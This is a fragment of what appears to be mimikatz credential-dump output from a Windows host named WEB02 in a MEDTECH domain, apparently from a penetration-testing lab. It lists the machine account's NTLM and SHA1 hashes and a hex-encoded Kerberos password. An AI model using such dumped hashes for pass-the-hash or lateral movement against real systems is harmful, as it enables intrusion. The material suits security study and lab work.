Session           : UndefinedLogonType from 0
User Name         : (null)
Domain            : (null)
Logon Server      : (null)
Logon Time        : 4/17/2024 12:28:43 PM
SID               : 
        msv :
         [00000003] Primary
         * Username : WEB02$
         * Domain   : MEDTECH
         * NTLM     : 95eb897dd6e14226286a544fe5a131d5
         * SHA1     : fb64454756c6379067715db6dbc97384818a6776
        tspkg :
        wdigest :
        kerberos :
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 999 (00000000:000003e7)
Session           : UndefinedLogonType from 0
User Name         : WEB02$
Domain            : MEDTECH
Logon Server      : (null)
Logon Time        : 4/17/2024 12:28:43 PM
SID               : S-1-5-18
        msv :
        tspkg :
        wdigest :
         * Username : WEB02$
         * Domain   : MEDTECH
         * Password : (null)
        kerberos :
         * Username : web02$
         * Domain   : MEDTECH.COM
         * Password : 09 10 b5 1b 10 b9 46 19 39 30 d6 81 4b 5d 34 5f 22 82 70 23 af 78 ca b5 fe 71 35 74 be ac ce e9 d7 84 16 f4 cf 7c e5 b0 0a b8 b5 18 51 d1 ab 00 cd 41 88 92 c7 c1 48 ab 57 ef d8 3c 86 d9 bb 82 3b a8 14 72 d5 3d 4a ce b6 54 ec af 26 d3 6c b1 39 49 b8 69 91 96 92 70 3e 06 cb 47 fb 3c 8b da 66 b8 93 0c 4e 33 60 13 9d 0c dd 14 0b 06 6f 0a df 6c 37 9c df 90 f4 cb 25 f7 10 6b a4 28 98 3e c7 29 a2 20 6c fe e4 cd ca b4 d0 09 0a 01 78 12 c7 47 b1 5e c4 3c ec 63 a6 79 44 fd f1 c4 95 9c 66 70 15 c7 2c 34 a0 48 23 b5 01 fa c2 40 96 42 0b 19 6b bf 7f 84 c8 11 a9 a6 99 71 b6 41 85 ad 54 3b 3f e3 45 6a 44 f4 d0 b2 5f 54 24 f0 b0 9a 88 85 75 28 7c 47 af 30 37 56 2c ff a5 df 91 b7 72 1c 7a 89 14 c6 15 d3 cf 4e 65 1d 94 2d fe 96 
        ssp :
        credman :
        cloudap :

```